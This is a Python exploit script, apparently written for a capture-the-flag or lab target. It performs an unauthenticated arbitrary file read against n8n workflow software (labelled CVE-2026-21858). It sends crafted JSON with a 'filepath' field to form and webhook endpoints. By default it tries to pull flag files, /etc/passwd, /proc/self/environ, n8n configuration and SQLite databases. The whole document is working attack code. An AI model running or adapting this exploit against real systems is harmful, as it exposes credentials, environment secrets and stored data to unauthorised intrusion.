#!/usr/bin/env python3
# Ni8mare (CVE-2026-21858) unauth arbitrary-file-read for n8n <1.121.0
# Usage: python3 ni8mare.py <form_path> [file_to_read]
#   e.g. python3 ni8mare.py prescriptions /home/local.txt
# With no file arg, it tries a list of likely flag/DB locations.
import sys, json, random, string, urllib.request as u

HOST = "http://10.8.0.100:5678"

def rnd(n): return ''.join(random.choices(string.ascii_lowercase+string.digits, k=n))

def read(form, path):
    body = {"data": {}, "files": {"f-"+rnd(6): {
        "filepath": path,
        "originalFilename": rnd(8)+".bin",
        "mimetype": "application/octet-stream",
        "size": random.randint(10000, 99999)}}}
    for base in ("form", "webhook", "form-test", "webhook-test"):
        url = f"{HOST}/{base}/{form}"
        req = u.Request(url, data=json.dumps(body).encode(),
                        headers={"Content-Type": "application/json"}, method="POST")
        try:
            r = u.urlopen(req, timeout=120)
            data = r.read()
            if data:
                return base, r.status, data
        except u.HTTPError as e:
            b = e.read()
            if b and b'not registered' not in b and b'Cannot POST' not in b:
                return base, e.code, b
        except Exception as ex:
            print(f"  [{base}] err {str(ex)[:50]}")
    return None, None, None

def show(form, path):
    base, st, data = read(form, path)
    if data is None:
        print(f"[-] {path}: no response (wrong path/method, or no Respond node)")
        return
    txt = data[:4000].decode(errors="replace")
    flaggy = "flag" in txt.lower()
    print(f"[+] via /{base}/ [{st}] {path}  ({len(data)} bytes){'  <<< FLAG?' if flaggy else ''}")
    print("    " + txt.replace("\n", "\n    ")[:1500])
    print("-"*60)

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("usage: python3 ni8mare.py <form_path> [file]"); sys.exit(1)
    form = sys.argv[1]
    if len(sys.argv) >= 3:
        show(form, sys.argv[2])
    else:
        for p in ["/home/local.txt", "/flag", "/flag.txt", "/root/local.txt",
                  "/proc/self/environ",
                  "/app/beemed.db", "/app/data.db", "/app/database.sqlite", "/app/app.db",
                  "/data/beemed.db", "/data/database.sqlite",
                  "/home/node/.n8n/database.sqlite", "/home/node/.n8n/config",
                  "/etc/passwd"]:
            show(form, p)
